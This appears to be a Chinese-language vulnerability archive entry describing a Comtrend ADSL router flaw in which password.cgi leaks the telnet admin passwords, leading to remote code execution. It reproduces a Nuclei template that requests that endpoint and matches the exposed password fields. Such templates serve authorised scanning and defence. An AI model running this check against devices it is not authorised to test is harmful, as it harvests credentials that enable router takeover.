---
title: 'comtrend-password-exposure: Comtrend ADSL - Remote Code Execution'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Comtrend ADSL
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/comtrend-password-exposure.yaml
biupoc_url: https://poc.biu.life/ti/_KSjKDMwqkfpZYFhe98gUxoMHpGp8lMDzagNNiXnhEHcyA1hDvut1NCfu49c2Ag4dprsuouS0QKfp15FLKEl_yAagPwUvgsx5mLU96lQFuu44w
references:
- https://pentest-tools.com/vulnerabilities-exploits/comtrend-adsl-remote-code-execution_25631
- https://www.exploit-db.com/exploits/16275
- https://s4e.io/tools/comtrend-adsl-remote-code-execution
- https://www.vfocus.net/art/20171227/14093.html
---

# comtrend-password-exposure: Comtrend ADSL - Remote Code Execution

> 数据来源：[BiuPoC](https://poc.biu.life/ti/_KSjKDMwqkfpZYFhe98gUxoMHpGp8lMDzagNNiXnhEHcyA1hDvut1NCfu49c2Ag4dprsuouS0QKfp15FLKEl_yAagPwUvgsx5mLU96lQFuu44w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Comtrend ADSL
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Comtrend ADSL CT-5367 C01_R12 router is susceptible to remote code execution. A remote user can execute arbitrary commands via the telnet interface, The password for this interface is leaked to unauthenticated users via the password.cgi endpoint.

## PoC

```yaml
id: comtrend-password-exposure

info:
  name: Comtrend ADSL - Remote Code Execution
  author: geeknik
  severity: high
  description: Comtrend ADSL CT-5367 C01_R12 router is susceptible to remote code execution. A remote user can execute arbitrary commands via the telnet interface, The password for this interface is leaked to unauthenticated users via the password.cgi endpoint.
  reference:
    - https://www.exploit-db.com/exploits/16275
  metadata:
    max-request: 1
  tags: router,exposure,iot,rce,edb,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/password.cgi"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "pwdAdmin ="
          - "pwdSupport ="
          - "pwdUser ="
        condition: and
# digest: 4a0a00473045022100d866c445c22b896f1bdec4e36ec8d087b0834bc1bbb9fd8efc85d32e3081ac220220009ba56bab9df228a8220a026cfde4f4ee58680b2164c7224b93778b2950e0b4:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_comtrend-password-exposure-comtrend-adsl-remote-code-execution.yaml`](../../pocs/2025/2025_comtrend-password-exposure-comtrend-adsl-remote-code-execution.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/comtrend-password-exposure.yaml
- https://pentest-tools.com/vulnerabilities-exploits/comtrend-adsl-remote-code-execution_25631
- https://www.exploit-db.com/exploits/16275
- https://s4e.io/tools/comtrend-adsl-remote-code-execution
- https://www.vfocus.net/art/20171227/14093.html
